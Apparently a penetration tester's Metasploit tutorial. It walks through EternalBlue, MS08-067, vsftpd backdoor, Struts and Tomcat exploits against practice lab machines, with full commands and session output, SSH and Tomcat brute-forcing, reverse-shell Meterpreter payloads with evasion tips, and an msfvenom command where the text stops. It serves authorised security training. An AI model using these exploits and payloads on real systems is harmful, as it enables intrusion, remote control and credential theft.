# Advanced Metasploit Framework Cyber Security Notes

By Md Esrafil Hossen — Cybersecurity Professional, Founder & CEO, Synvora IT

![Advanced Metasploit Framework Cyber Security Notes](../assets/metasploit-banner.png)

I work in the Metasploit Framework every time I test a network. These are my working notes, gathered from the best professional research I could find: the official Metasploit documentation at docs.metasploit.com, Metasploit Unleashed by OffSec, HackTricks, the EC-Council Metasploit cheat sheet, Compass Security's Hacking Tools Cheat Sheet, and professional pentest write-ups. Only test systems you own or have written permission to test. Every technique here is written for a legal practice target: Hack The Box machines (Blue, Lame, Legacy), TryHackMe rooms (Metasploit: Introduction, Metasploit: Exploitation, Metasploit: Meterpreter, Blue), and Metasploitable 2 and 3 in my own lab. Lab addresses in this file (10.10.10.0/24, 10.10.14.0/24, 192.168.1.0/24) are examples from those labs — replace them with your own lab addresses.

## How I run a Metasploit test

When I get a target for a test, I work in this order and I do not skip steps.

```
Enumerate first (Nmap, service versions, SMB/HTTP/SSH banners)
  → Database:  new workspace, db_nmap, hosts, services — the database
               is my memory of the engagement
  → Scan:      auxiliary scanners matched to open services
  → Match:     search for the service and version, read info, check rank
  → Confirm:   check the target first, exploit second — never the
               other way round on a live engagement
  → Session:   Meterpreter, migrate to a stable process, gather
               credentials, escalate, pivot only inside scope
  → Report:    loot, creds, hosts, vulns — every finding with the exact
               module, options and output that produced it
```

Why this order: an exploit run against a service I never fingerprinted is a crash waiting to happen, and a session I never recorded in the database is evidence I will lose. The framework finds candidates. I prove vulnerabilities.

## 1. msfconsole setup, database, and workspaces

Metasploit is a module loader with a console glued to it. Everything I do is selecting a module, setting its options, and running it. The current release line is 6.x — check yours first, because module paths and payload names change between releases.

```
# First run on Kali — start the database backend first
sudo service postgresql start
msfdb init

# Start the console (quiet, no banner)
msfconsole -q

msf6 > version
Framework: 6.5.x-dev
msf6 > db_status
[*] Connected to msf. Connection type: postgresql.

# If the database is not connected, nothing below works —
# hosts, services, vulns, creds and loot all live in PostgreSQL.
# Fix it before doing anything else:
msf6 > db_disconnect
msf6 > db_connect msf:msf@127.0.0.1/msf
```

Workspaces are how I keep engagements apart. One workspace per target network, one per phase when the engagement is large. The default workspace is where everything lands if I forget — and forgetting is how findings from two clients end up in one report.

```
# List workspaces — the * marks the current one
msf6 > workspace
* default

# One workspace per engagement
msf6 > workspace -a htb-blue
[*] Added workspace: htb-blue
msf6 > workspace -a htb-lame
msf6 > workspace htb-blue
[*] Workspace: htb-blue

# Rename and delete
msf6 > workspace -r htb-blue htb-blue-retest
msf6 > workspace -d htb-blue-retest

# Everything I do now is recorded against htb-blue only.
# Hosts, services, credentials and loot stay separated.
```

Global options survive module switches. Local options do not. That distinction is the source of half the "why did my exploit use the wrong IP" mistakes.

```
# setg — global, persists across every module I select next
msf6 > setg RHOSTS 10.10.10.40
msf6 > setg LHOST 10.10.14.5
msf6 > setg LPORT 4444
msf6 > setg THREADS 10

# set — local to the current module only
msf6 exploit(ms17_010_eternalblue) > set RPORT 445

# Check what is set, globally and locally
msf6 > show options
msf6 > getg LHOST

# Clear one value, or all globals
msf6 > unset RHOSTS
msf6 > unsetg LHOST
msf6 > unsetg all
```

Console habits that save hours:

```
msf6 > help                    # every core command, grouped
msf6 > help sessions           # help for one command
msf6 > version                 # framework version
msf6 > banner                  # fresh banner
msf6 > spool /tmp/msf.log      # log ALL console output to a file
msf6 > spool off               # stop logging
msf6 > grep eternalblue search smb
                               # grep the output of any command
msf6 > connect 10.10.10.40 445 # built-in netcat clone — test a port
                               # without leaving the console
msf6 > irb                     # Ruby shell inside the console
msf6 > loadpath /opt/my-modules
                               # load custom modules from a directory
msf6 > edit                    # open the current module in $EDITOR
msf6 > back                    # leave the current module
msf6 > exit                    # leave the console
```

## 2. The module system: search, info, show options, show targets

Metasploit ships with roughly 2,300 exploits, 1,300 payloads, 1,200 auxiliary modules and 400 post-exploitation modules — the banner shows the exact counts on every release. The module types:

```
exploit/    code that triggers a vulnerability and delivers a payload
auxiliary/  scanners, brute-forcers, fuzzers, protocol tools — no session
post/       runs on an existing session: gather, escalate, persist
payload/    the code that runs on the target after exploitation
encoder/    transforms payload bytes (obfuscation, bad-character removal)
nop/        no-operation sleds that keep instruction alignment
evasion/    payload builders that dodge antivirus and EDR
```

Search is a filter language, not a keyword box. I use it to cut 2,300 exploits down to the three that match my target.

```
# Plain keyword search
msf6 > search eternalblue
msf6 > search tomcat

# Filtered search — this is how I actually search
msf6 > search type:exploit platform:windows smb
msf6 > search type:exploit cve:2017-0144
msf6 > search type:auxiliary name:http version
msf6 > search type:post platform:windows gather
msf6 > search type:payload platform:windows arch:x64 meterpreter
msf6 > search rank:excellent platform:linux

# Search filters I use constantly
type:exploit | type:auxiliary | type:post | type:payload | type:encoder
platform:windows | platform:linux | platform:multi
arch:x86 | arch:x64
cve:2017-0144
rank:excellent | rank:great | rank:good | rank:normal
author:rapid7
name:smb

# Select by number from the last search, or by full path
msf6 > use 0
msf6 > use exploit/windows/smb/ms17_010_eternalblue
```

Before I run anything, I read `info`. It tells me the rank, the disclosure date, the references, whether the module has a `check` method, and which payloads are compatible. An exploit I have not read is an exploit I do not understand.

```
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010_eternalblue) > info

       Name: MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
     Module: exploit/windows/smb/ms17_010_eternalblue
   Platform: Windows
       Arch: x64
 Privileged: Yes
    License: Metasploit Framework License (BSD)
       Rank: Average
  Disclosed: 2017-03-14

Provided by:
  Equation Group
  Shadow Brokers
  Sean Dillon <sean.dillon@risksense.com>
  ...

Available targets:
  Id  Name
  --  ----
  0   Automatic Target

Check supported:
  Yes

Options:
  Name           Current Setting  Required  Description
  ----           ---------------  --------  -----------
  RHOSTS                          yes       The target host(s)
  RPORT          445              yes       The target port (TCP)
  SMBDomain                       no        The Windows domain to use
  SMBPass                         no        The password for the
                                             specified username
  SMBUser                         no        The username to authenticate
                                             as
  ...

Payload information:
  Space: 1024

Description:
  This module is a port of the Equation Group ETERNALBLUE exploit,
  part of the FuzzBunch toolkit released by the Shadow Brokers.
```

`show options` lists what I must set. `show targets` lists the product versions the exploit supports. `show payloads` lists every payload compatible with this exploit — and this is where most payload mistakes are caught before they happen.

```
msf6 exploit(ms17_010_eternalblue) > show options
msf6 exploit(ms17_010_eternalblue) > show targets
msf6 exploit(ms17_010_eternalblue) > show payloads
msf6 exploit(ms17_010_eternalblue) > show advanced
msf6 exploit(ms17_010_eternalblue) > show evasion
msf6 exploit(ms17_010_eternalblue) > show references

# show advanced reveals the options that matter on real engagements:
#   VerifyTarget, WfsDelay, ConnectTimeout, SMB::AlwaysEncrypt
# show evasion reveals encoder and evasion options for the payload.
```

## 3. Exploit ranking and reliability: read the rank, use check, pick targets

Every exploit module carries a rank — the author's estimate of reliability and of how likely it is to crash the target service. Rank is the first thing I read in `info`, and it decides whether I run the module at all on a live engagement.

```
Rank          Numeric  Meaning
----          -------  -------
Excellent     600      Never crashes the service. SQL injection,
                      command execution, file inclusion — the exploit
                      cannot corrupt memory. Safe to run.
Great         500      Default target AND auto-detects the right
                      target, or uses an app-specific return address
                      after a version check.
Good          400      Default target, and it is the common case for
                      that software. Does not auto-detect.
Normal        300      Reliable, but depends on a specific version
                      that is not the common case, and cannot
                      auto-detect reliably.
Average       200      Generally unreliable or hard to exploit, but
                      50% or better success on common platforms.
                      EternalBlue is Average — and still the most
                      used exploit in the framework.
Low           100      Nearly impossible to exploit, under 50%
                      success on common platforms.
Manual        0        Unstable, or a DoS, or useless unless the
                      operator configures it by hand.
```

The rank is a claim, not a guarantee. I verify it in the lab first, on a copy of the target, before I run it against anything that matters. The framework itself will refuse to run low-ranked exploits unless I opt in — that is a safety feature, not an annoyance.

```
# Find only reliable exploits for my target
msf6 > search type:exploit platform:windows rank:excellent smb
msf6 > search type:exploit cve:2017-0144 rank:great

# The check command — the most important habit in this file.
# It tests whether the target is vulnerable WITHOUT exploiting it.
# Run it before exploit on every engagement.
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 10.10.10.40
msf6 exploit(ms17_010_eternalblue) > check
[*] 10.10.10.40:445 - Target OS: Windows 7 Professional 7601 Service Pack 1
[*] 10.10.10.40:445 - Built a write-what-where primitive...
[+] 10.10.10.40:445 - The target is vulnerable.

# A check that says "not vulnerable" saves me from crashing a
# service for nothing. A check that says "vulnerable" is not proof —
# the exploit still has to land.

# Targets: pick the exact product version when you know it.
msf6 exploit(ms08_067_netapi) > show targets
   Id  Name
   --  ----
   0   Automatic Targeting
   1   Windows 2000 Universal
   2   Windows XP SP0/SP1 Universal
   3   Windows XP SP2 English (AlwaysOn NX)
   ...
msf6 exploit(ms08_067_netapi) > set TARGET 0
# Automatic targeting fingerprints first and picks the target itself.
# When I know the exact version from enumeration, I set it by hand —
# automatic targeting is a guess, and a wrong guess crashes the service.
```

Rules I follow on every engagement:

```
1. check before exploit, every time, no exceptions.
2. Excellent and Great ranks run first. Average and below get a lab
   rehearsal first, on a copy of the target.
3. Never run a memory-corruption exploit against a production service
   without a written plan and a rollback — a crashed service is a
   finding I created, not one I found.
4. Set WfsDelay high enough for slow targets (default 2 seconds is
   often too short over a VPN):
   set WfsDelay 10
5. If an exploit fails twice with the same error, stop and read the
   module source (edit command) instead of running it a third time.
   The answer is usually in the code comments.
```

## 4. Auxiliary scanners, hands-on

Auxiliary modules do not deliver a payload and do not create a session. They enumerate, fingerprint, and brute-force. I run them before any exploit, because the exploit I pick depends entirely on what they find.

```
# Port scan through Metasploit (TCP connect scan)
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-1000
msf6 auxiliary(scanner/portscan/tcp) > set THREADS 20
msf6 auxiliary(scanner/portscan/tcp) > run

# SYN scan (faster, needs root)
msf6 > use auxiliary/scanner/portscan/syn
msf6 auxiliary(scanner/portscan/syn) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/portscan/syn) > set PORTS 1-1000
msf6 auxiliary(scanner/portscan/syn) > run

# The database remembers the results — services are queryable later
msf6 > services
msf6 > services -p 445
```

SMB enumeration — the first thing I run on any Windows target:

```
msf6 > use auxiliary/scanner/smb/smb_version
msf6 auxiliary(scanner/smb/smb_version) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/smb/smb_version) > run
[*] 10.10.10.40:445 - Host could not be identified: Unix (Samba 3.0.20)
# On a Windows host this returns the exact OS build — the single most
# useful line in the whole engagement, because it picks my exploit target.

msf6 > use auxiliary/scanner/smb/smb_enumshares
msf6 auxiliary(scanner/smb/smb_enumshares) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/smb/smb_enumshares) > run
# Lists every share and whether I can read or write it.
# An open writable share is a finding by itself.

msf6 > use auxiliary/scanner/smb/smb_enumusers
msf6 auxiliary(scanner/smb/smb_enumusers) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/smb/smb_enumusers) > run
# Enumerates domain and local users over SMB — usernames for every
# brute-force and password-spray list I build later.

# EternalBlue vulnerability check (safe, no exploit)
msf6 > use auxiliary/scanner/smb/smb_ms17_010
msf6 auxiliary(scanner/smb/smb_ms17_010) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/smb/smb_ms17_010) > run
[+] 10.10.10.40:445 - Host is likely VULNERABLE to MS17-010!
# This is the check I run before touching the exploit module.
```

SSH, HTTP, FTP, database scanners — same pattern, different service:

```
# SSH version and login brute-force
msf6 > use auxiliary/scanner/ssh/ssh_version
msf6 auxiliary(scanner/ssh/ssh_version) > set RHOSTS 10.10.10.3
msf6 auxiliary(scanner/ssh/ssh_version) > run

msf6 > use auxiliary/scanner/ssh/ssh_login
msf6 auxiliary(scanner/ssh/ssh_login) > set RHOSTS 10.10.10.3
msf6 auxiliary(scanner/ssh/ssh_login) > set USERNAME msfadmin
msf6 auxiliary(scanner/ssh/ssh_login) > set PASSWORD msfadmin
msf6 auxiliary(scanner/ssh/ssh_login) > set STOP_ON_SUCCESS true
msf6 auxiliary(scanner/ssh/ssh_login) > run
# With USER_FILE and PASS_FILE instead of single values it becomes a
# credential spray. STOP_ON_SUCCESS stops at the first hit — on a
# password-spray I set it false and BRUTEFORCE_SPEED low to avoid
# locking accounts.

# HTTP version and directory scan
msf6 > use auxiliary/scanner/http/http_version
msf6 auxiliary(scanner/http/http_version) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/http/http_version) > run

msf6 > use auxiliary/scanner/http/dir_scanner
msf6 auxiliary(scanner/http/dir_scanner) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/http/dir_scanner) > set DICTIONARY /usr/share/wordlists/dirb/common.txt
msf6 auxiliary(scanner/http/dir_scanner) > run

# FTP version
msf6 > use auxiliary/scanner/ftp/ftp_version
msf6 auxiliary(scanner/ftp/ftp_version) > set RHOSTS 10.10.10.3
msf6 auxiliary(scanner/ftp/ftp_version) > run

# MySQL and MSSQL
msf6 > use auxiliary/scanner/mysql/mysql_version
msf6 auxiliary(scanner/mysql/mysql_version) > set RHOSTS 10.10.10.3
msf6 auxiliary(scanner/mysql/mysql_version) > run

msf6 > use auxiliary/scanner/mssql/mssql_ping
msf6 auxiliary(scanner/mssql/mssql_ping) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/mssql/mssql_ping) > run

# Heartbleed check (safe, read-only)
msf6 > use auxiliary/scanner/ssl/openssl_heartbleed
msf6 auxiliary(scanner/ssl/openssl_heartbleed) > set RHOSTS 10.10.10.3
msf6 auxiliary(scanner/ssl/openssl_heartbleed) > set RPORT 443
msf6 auxiliary(scanner/ssl/openssl_heartbleed) > run
```

Every auxiliary run that finds a credential stores it in the database automatically. `creds` at the end of the day is the list of everything I can reuse.

## 5. EternalBlue, full walkthrough (Hack The Box Blue)

Lab: Hack The Box "Blue" (10.10.10.40), Windows 7, SMB on 445, MS17-010 unpatched. This is the exploit I have run more than any other, and the one most operators get wrong by skipping the checks.

```
# Step 1 — fingerprint the target
msf6 > workspace -a htb-blue
msf6 > db_nmap -sV -Pn 10.10.10.40
[*] Nmap: Starting Nmap 7.94
[*] Nmap: 135/tcp open  msrpc
[*] Nmap: 139/tcp open  netbios-ssn
[*] Nmap: 445/tcp open  microsoft-ds
[*] Nmap: 49152/tcp open  msrpc
msf6 > hosts
msf6 > services

# Step 2 — confirm the vulnerability with the scanner, not the exploit
msf6 > use auxiliary/scanner/smb/smb_ms17_010
msf6 auxiliary(scanner/smb/smb_ms17_010) > set RHOSTS 10.10.10.40
msf6 auxiliary(scanner/smb/smb_ms17_010) > run
[+] 10.10.10.40:445 - Host is likely VULNERABLE to MS17-010!

# Step 3 — select the exploit, read it, check it
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010_eternalblue) > info
# Rank: Average. That means: reliable enough on the right target,
# but it CAN crash the service. Lab first, always.
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 10.10.10.40
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(ms17_010_eternalblue) > set LHOST 10.10.14.5
msf6 exploit(ms17_010_eternalblue) > set LPORT 4444
msf6 exploit(ms17_010_eternalblue) > check
[+] 10.10.10.40:445 - The target is vulnerable.

# Step 4 — run it
msf6 exploit(ms17_010_eternalblue) > exploit
[*] Started reverse TCP handler on 10.10.14.5:4444
[*] 10.10.10.40:445 - Connecting to target for exploitation.
[+] 10.10.10.40:445 - Connection established for exploitation.
[+] 10.10.10.40:445 - Target OS selected valid for OS indicated by SMB reply
[*] 10.10.10.40:445 - CORE raw buffer dump (51 bytes)
[*] 10.10.10.40:445 - 0x00000000  57 69 6e 64 6f 77 73 20 37 20 50 72 6f 66 65 73 73
[*] 10.10.10.40:445 - Trying exploit with 12 Groom Allocations.
[*] 10.10.10.40:445 - Sending all but last fragment of exploit packet
[*] 10.10.10.40:445 - Sending SMBv2 buffers
[*] 10.10.10.40:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 10.10.10.40:445 - Sending final SMBv2 buffers.
[*] 10.10.10.40:445 - Sending last fragment of exploit packet!
[*] 10.10.10.40:445 - Receiving response from SMBv2 buffer...
[*] 10.10.10.40:445 - Sending egg to corrupted connection.
[*] 10.10.10.40:445 - Triggering free of corrupted buffer.
[*] 10.10.10.40:445 - Opening SYSTEM token.
[*] 10.10.10.40:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] 10.10.10.40:445 - Sending egg to corrupted connection.
[*] 10.10.10.40:445 - Triggering free of corrupted buffer.
[*] Sending stage (200262 bytes) to 10.10.10.40
[*] Meterpreter session 1 opened (10.10.14.5:4444 -> 10.10.10.40:49159)

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
# EternalBlue lands as SYSTEM. No privilege escalation needed.
# That is why it is still the first exploit I try on an unpatched
# Windows 7 / Server 2008 target.

# Step 5 — stabilise the session immediately
meterpreter > sysinfo
meterpreter > getpid
meterpreter > ps
meterpreter > migrate 1234
# Migrate to a long-lived process (explorer.exe, svchost.exe) before
# doing anything else — the exploited process can die and take the
# session with it.
```

What goes wrong with EternalBlue, and how I fix it:

```
Symptom:  "Target is not vulnerable" from check, but smb_ms17_010 said vulnerable.
Fix:      The target is patched, or SMBv1 is disabled. Move on — do not
          force it. The exploit will crash the service.

Symptom:  Exploit runs, no session, "Exploit completed, but no session
          was created."
Fix:      1. LHOST is wrong — the target cannot route back to it.
             set LHOST to the IP on the same network as the target.
          2. Firewall on Kali is blocking 4444.
             sudo ufw allow 4444/tcp
          3. The target is 32-bit and I used an x64 payload.
             set PAYLOAD windows/meterpreter/reverse_tcp

Symptom:  "Connection reset" mid-exploit, service stops responding.
Fix:      The exploit crashed the target. Wait 60 seconds, check the
          service again. On a lab, reboot the target. On an engagement,
          report it and stop — I caused an outage.

Symptom:  Session opens then dies within seconds.
Fix:      Migrate immediately on landing. The exploit spawns the payload
          in a short-lived process. My first three commands after any
          EternalBlue session are always: getuid, getpid, migrate.
```

EternalBlue without a payload — the command module:

```
# Run a single command on the target without opening a session.
# Useful when I only need proof, or when a session is too noisy.
msf6 > use auxiliary/admin/smb/ms17_010_command
msf6 auxiliary(admin/smb/ms17_010_command) > set RHOSTS 10.10.10.40
msf6 auxiliary(admin/smb/ms17_010_command) > set COMMAND whoami
msf6 auxiliary(admin/smb/ms17_010_command) > run
[+] 10.10.10.40:445 - Command completed successfully
    Output: nt authority\system
```

## 6. MS08-067 and vsftpd, full walkthroughs (Hack The Box Legacy, Metasploitable 2)

Lab: Hack The Box "Legacy" (10.10.10.4), Windows XP, SMB on 445. And Metasploitable 2 (192.168.1.10), vsftpd 2.3.4 on port 21. Two of the oldest exploits in the framework, and still the ones I reach for first on old targets — because they are reliable when the fingerprint is right.

```
# MS08-067 — Legacy
msf6 > workspace -a htb-legacy
msf6 > db_nmap -sV -Pn 10.10.10.4
[*] Nmap: 445/tcp open  microsoft-ds

msf6 > use auxiliary/scanner/smb/smb_version
msf6 auxiliary(scanner/smb/smb_version) > set RHOSTS 10.10.10.4
msf6 auxiliary(scanner/smb/smb_version) > run
[*] 10.10.10.4:445 - Host is running Windows XP SP3

msf6 > use exploit/windows/smb/ms08_067_netapi
msf6 exploit(ms08_067_netapi) > show targets
   Id  Name
   --  ----
   0   Automatic Targeting
   1   Windows 2000 Universal
   2   Windows XP SP0/SP1 Universal
   3   Windows XP SP2 English (AlwaysOn NX)
   4   Windows XP SP3 English (AlwaysOn NX)
   ...
msf6 exploit(ms08_067_netapi) > set RHOSTS 10.10.10.4
msf6 exploit(ms08_067_netapi) > set TARGET 0
msf6 exploit(ms08_067_netapi) > set PAYLOAD windows/meterpreter/reverse_tcp
msf6 exploit(ms08_067_netapi) > set LHOST 10.10.14.5
msf6 exploit(ms08_067_netapi) > set LPORT 4444
msf6 exploit(ms08_067_netapi) > check
[*] 10.10.10.4:445 - The target is vulnerable.
msf6 exploit(ms08_067_netapi) > exploit
[*] Meterpreter session 1 opened (10.10.14.5:4444 -> 10.10.10.4:1034)

# If Automatic Targeting fails, set the target by hand from the
# version I fingerprinted. On XP SP3 English, that is target 4.
# A wrong target here is the most common cause of a crash.
msf6 exploit(ms08_067_netapi) > set TARGET 4
msf6 exploit(ms08_067_netapi) > exploit
```

```
# vsftpd 2.3.4 backdoor — Metasploitable 2
# The backdoor triggers when the FTP username contains ":)"
# and opens a shell on port 6200. No authentication needed.
msf6 > workspace -a metasploitable2
msf6 > db_nmap -sV -Pn 192.168.1.10
[*] Nmap: 21/tcp open  ftp  vsftpd 2.3.4

msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(vsftpd_234_backdoor) > set RHOSTS 192.168.1.10
msf6 exploit(vsftpd_234_backdoor) > set PAYLOAD cmd/unix/interact
msf6 exploit(vsftpd_234_backdoor) > exploit
[*] 192.168.1.10:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 192.168.1.10:21 - USER: 331 Please specify the password.
[*] Found the shell.
[*] Command shell session 1 opened (192.168.1.5:4444 -> 192.168.1.10:6200)

# The session is a plain shell as root. Upgrade it to Meterpreter:
msf6 > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session 1
[*] Upgrading session ID: 1
[*] Meterpreter session 2 opened
msf6 > sessions -i 2
meterpreter > getuid
Server username: root
```

## 7. Struts and Tomcat, full walkthroughs

Lab: a Struts 2 target (OGNL content-type injection, CVE-2017-5638) and a Tomcat manager with weak credentials. Web exploits are where I spend most of my time after SMB, because web applications are the most common way in.

```
# Apache Struts 2 — CVE-2017-5638, OGNL injection in Content-Type
msf6 > use exploit/multi/http/struts2_content_type_ognl
msf6 exploit(struts2_content_type_ognl) > show targets
   Id  Name
   --  ----
   0   Automatic
   1   Unix (In-Memory)
   2   Windows (In-Memory)
   3   Linux (Dropper)
   4   Windows (Dropper)
msf6 exploit(struts2_content_type_ognl) > set RHOSTS 10.10.10.40
msf6 exploit(struts2_content_type_ognl) > set RPORT 8080
msf6 exploit(struts2_content_type_ognl) > set TARGETURI /struts2-showcase/
msf6 exploit(struts2_content_type_ognl) > set TARGET 1
msf6 exploit(struts2_content_type_ognl) > set PAYLOAD linux/x64/meterpreter/reverse_tcp
msf6 exploit(struts2_content_type_ognl) > set LHOST 10.10.14.5
msf6 exploit(struts2_content_type_ognl) > set LPORT 4444
msf6 exploit(struts2_content_type_ognl) > check
[+] 10.10.10.40:8080 - The target is vulnerable.
msf6 exploit(struts2_content_type_ognl) > exploit
[*] Meterpreter session 1 opened

# Target choice matters here: In-Memory (1/2) runs the payload in
# memory and leaves nothing on disk. Dropper (3/4) writes a file.
# On a target with antivirus, In-Memory is the first try.
# If the target OS is unknown, Automatic (0) fingerprints it.
```

```
# Tomcat manager — weak credentials, then WAR upload
# Step 1 — brute-force the manager login
msf6 > use auxiliary/scanner/http/tomcat_mgr_login
msf6 auxiliary(scanner/http/tomcat_mgr_login) > set RHOSTS 10.10.10.3
msf6 auxiliary(scanner/http/tomcat_mgr_login) > set RPORT 8180
msf6 auxiliary(scanner/http/tomcat_mgr_login) > set USERNAME tomcat
msf6 auxiliary(scanner/http/tomcat_mgr_login) > set PASSWORD s3cret
msf6 auxiliary(scanner/http/tomcat_mgr_login) > run
[+] 10.10.10.3:8180 - Login Successful: tomcat:s3cret

# Step 2 — upload a WAR that contains the payload
msf6 > use exploit/multi/http/tomcat_mgr_upload
msf6 exploit(tomcat_mgr_upload) > set RHOSTS 10.10.10.3
msf6 exploit(tomcat_mgr_upload) > set RPORT 8180
msf6 exploit(tomcat_mgr_upload) > set HttpUsername tomcat
msf6 exploit(tomcat_mgr_upload) > set HttpPassword s3cret
msf6 exploit(tomcat_mgr_upload) > set PAYLOAD java/meterpreter/reverse_tcp
msf6 exploit(tomcat_mgr_upload) > set LHOST 10.10.14.5
msf6 exploit(tomcat_mgr_upload) > set LPORT 4444
msf6 exploit(tomcat_mgr_upload) > exploit
[*] Meterpreter session 1 opened

# The same pattern works for JBoss and GlassFish:
#   exploit/multi/http/jboss_maindeployer
#   exploit/multi/http/glassfish_deployer
# The method is identical: valid manager credentials + deploy a
# packaged payload. The credentials are the hard part; the exploit
# is the easy part.
```

## 8. Payloads: staged vs stageless, reverse vs bind, transports

Payload choice decides whether the session comes back at all. I pick the payload before I pick the exploit, because the exploit only delivers what the payload does.

```
Staged vs stageless — the most important distinction in Metasploit:

Staged    windows/meterpreter/reverse_tcp
          Slash in the middle. A small stager goes in first, then it
          downloads the full Meterpreter over the same connection.
          Small, flexible, but TWO network trips — the stager can be
          caught, and the second stage can fail.

Stageless windows/meterpreter_reverse_tcp
          Underscore in the middle. The FULL payload goes in one
          transfer. Larger, but one trip only — no second stage to
          intercept. Use stageless when the exploit has room for it,
          and when the target blocks the second connection.

Rule: staged when space is tight (buffer overflows), stageless when
I want reliability. On a modern network, stageless over HTTPS is my
default.
```

```
Reverse vs bind — who connects to whom:

Reverse   The target connects BACK to my listener. Works through NAT
          and most firewalls, because the connection is outbound.
          This is what I use 95% of the time.
          windows/x64/meterpreter/reverse_tcp
          windows/x64/meterpreter/reverse_https

Bind      My machine connects TO the target, on a port the payload
          opens. Use it when the target cannot reach me — inside a
          pivot, or behind a firewall that blocks outbound traffic.
          windows/x64/meterpreter/bind_tcp

# Reverse needs LHOST set to an IP the target can reach.
# Bind needs the target port open after exploitation.
# Through a pivot, reverse usually fails — use bind.
```

```
Transports — how the session talks back to me:

reverse_tcp     Plain TCP. Fast, simple, and the most signatured
                traffic in existence. Every IDS knows it.
reverse_https   TLS-encrypted, looks like normal HTTPS traffic on
                port 443. My default on any network with a defender.
reverse_http    Plain HTTP on port 80. Blends with web traffic.
reverse_tcp_rc4 RC4-encrypted TCP. Needs an RC4 password set.
reverse_winhttps
                WinHTTP-based HTTPS. Uses the Windows HTTP stack,
                so it looks like a native Windows client.
reverse_tcp_uuid
                Includes a UUID in the stager so the handler can
                tell sessions apart. Useful when many payloads call
                back to one listener.

# My defaults, in order:
#   1. windows/x64/meterpreter/reverse_https on 443
#   2. windows/x64/meterpreter_reverse_https (stageless) on 443
#   3. windows/x64/meterpreter/reverse_tcp on 4444 (lab only)
```

```
Payload families by platform:

Windows  windows/meterpreter/reverse_tcp
         windows/x64/meterpreter/reverse_tcp
         windows/meterpreter/reverse_https
         windows/x64/shell/reverse_tcp
         cmd/windows/reverse_powershell
Linux    linux/x64/meterpreter/reverse_tcp
         linux/x86/shell/reverse_tcp
         cmd/unix/reverse_python
         cmd/unix/reverse_bash
         cmd/unix/reverse_perl
         cmd/unix/reverse_netcat
PHP      php/meterpreter/reverse_tcp
Java     java/meterpreter/reverse_tcp
         java/jsp_shell_reverse_tcp
Python   python/meterpreter/reverse_tcp
Android  android/meterpreter/reverse_tcp
```

## 9. exploit/multi/handler, hands-on: exact listener setup

The handler is the listener every payload calls back to. Half of all "my payload did not work" problems are handler problems, not payload problems. I set it up before I generate the payload, so the listener is already waiting when the payload runs.

```
# Handler for a staged Windows x64 Meterpreter reverse TCP
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.10.14.5
msf6 exploit(multi/handler) > set LPORT 4444
msf6 exploit(multi/handler) > set ExitOnSession false
msf6 exploit(multi/handler) > exploit -j
[*] Exploit running as background job 0.
[*] Started reverse TCP handler on 10.10.14.5:4444

# ExitOnSession false is the option most people forget. Without it,
# the handler exits after the FIRST session, and the second payload
# that calls back finds nothing listening.

# Handler for reverse HTTPS on 443 (my default)
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_https
msf6 exploit(multi/handler) > set LHOST 10.10.14.5
msf6 exploit(multi/handler) > set LPORT 443
msf6 exploit(multi/handler) > set ExitOnSession false
msf6 exploit(multi/handler) > exploit -j

# Handler for a Linux payload
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD linux/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.10.14.5
msf6 exploit(multi/handler) > set LPORT 4444
msf6 exploit(multi/handler) > set ExitOnSession false
msf6 exploit(multi/handler) > exploit -j

# Check running jobs — a handler is a job
msf6 > jobs
Jobs
====

  Id  Name                    Payload                              Payload opts
  --  ----                    -------                              ------------
  0   Exploit: multi/handler  windows/x64/meterpreter/reverse_tcp  tcp://10.10.14.5:4444

# Kill a handler job
msf6 > jobs -k 0
msf6 > kill 0
```

Handler mistakes I have made and fixed:

```
Mistake:  LHOST set to 127.0.0.1 or to the wrong interface.
Fix:      LHOST must be the IP the target can route to. On a VPN,
          that is the tun0 address, not eth0. Check with ip addr.

Mistake:  Payload on the handler does not match the payload in
          the payload file. Staged handler + stageless payload (or
          the reverse) = no session, no error message.
Fix:      The handler payload and the generated payload must be
          IDENTICAL, including arch and transport.

Mistake:  Port already in use — "The address is already in use".
Fix:      jobs -l, kill the old handler, or pick a different LPORT.

Mistake:  Handler exits after one session.
Fix:      set ExitOnSession false BEFORE exploit -j.
```

## 10. msfvenom payload generation, hands-on

msfvenom replaced the old msfpayload and msfencode tools. It generates, encodes and formats the payload in one command. The syntax is always the same: payload, connection options, format, output file.

```
# See everything available
msfvenom -l payloads
msfvenom -l encoders
msfvenom -l formats
msfvenom -l platforms
msfvenom -l archs

# Options for one payload — what it needs before it will run
msfvenom -p windows/x64/meterpreter/reverse_tcp --list-options
```

Windows payloads:

```
# Staged Meterpreter, 64-bit, EXE
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o shell.exe

